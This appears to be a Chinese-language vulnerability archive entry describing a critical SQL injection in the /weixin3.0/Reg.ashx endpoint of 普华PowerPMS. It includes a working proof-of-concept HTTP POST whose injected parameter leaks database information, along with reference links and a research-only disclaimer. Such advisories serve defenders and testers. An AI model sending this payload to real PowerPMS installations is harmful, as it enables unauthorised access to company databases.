---
title: 普华PowerPMS /weixin3.0/Reg.ashx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入
vendor: ''
product: 普华PowerPMS
published: '2025-10-15'
poc: Public
language: http
source: https://gobysec.net/updates#Pu
biupoc_url: https://poc.biu.life/ti/xcIMk43n2n3KzevimbIuCxCv70yfKVTUTMC5-A99bGdFVVodiOAG-MZ92NK6kWXzyXa38BBwVdciSLb4hiAjjSEVQ7dHE4xmEa_p8Q
references:
- https://mrxn.net/jswz/powerpms-Reg-sqli.html
- https://www.gm7.org/archives/15955
- https://cn-sec.com/archives/4587267.html
- https://ddpoc.com/DVB-2025-10274.html
- https://bdziyi.com/59714/
---

# 普华PowerPMS /weixin3.0/Reg.ashx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xcIMk43n2n3KzevimbIuCxCv70yfKVTUTMC5-A99bGdFVVodiOAG-MZ92NK6kWXzyXa38BBwVdciSLb4hiAjjSEVQ7dHE4xmEa_p8Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入
- **影响产品**：普华PowerPMS
- **收录日期**：2025-10-15
- **PoC 状态**：Public

## 描述

PowerPMS 是一款综合性的企业管理系统，它集成了财务管理、销售管理、采购管理、仓储管理以及项目管理等多个功能模块。该系统采用模块化设计，可以根据企业的具体需求进行灵活的配置和二次开发。其接口/weixin3.0/Reg.ashx存在SQL注入漏洞，攻击者可通过该漏洞获取数据库敏感信息。

## PoC

```http
POST /weixin3.0/Reg.ashx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 23
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

hum=1'and 1<@@VERSION--
```

独立文件：[`pocs/2025/2025_普华powerpms-weixin3-0-reg-ashx-sql-注入漏洞.http`](../../pocs/2025/2025_普华powerpms-weixin3-0-reg-ashx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Pu
- https://mrxn.net/jswz/powerpms-Reg-sqli.html
- https://www.gm7.org/archives/15955
- https://cn-sec.com/archives/4587267.html
- https://ddpoc.com/DVB-2025-10274.html
- https://bdziyi.com/59714/
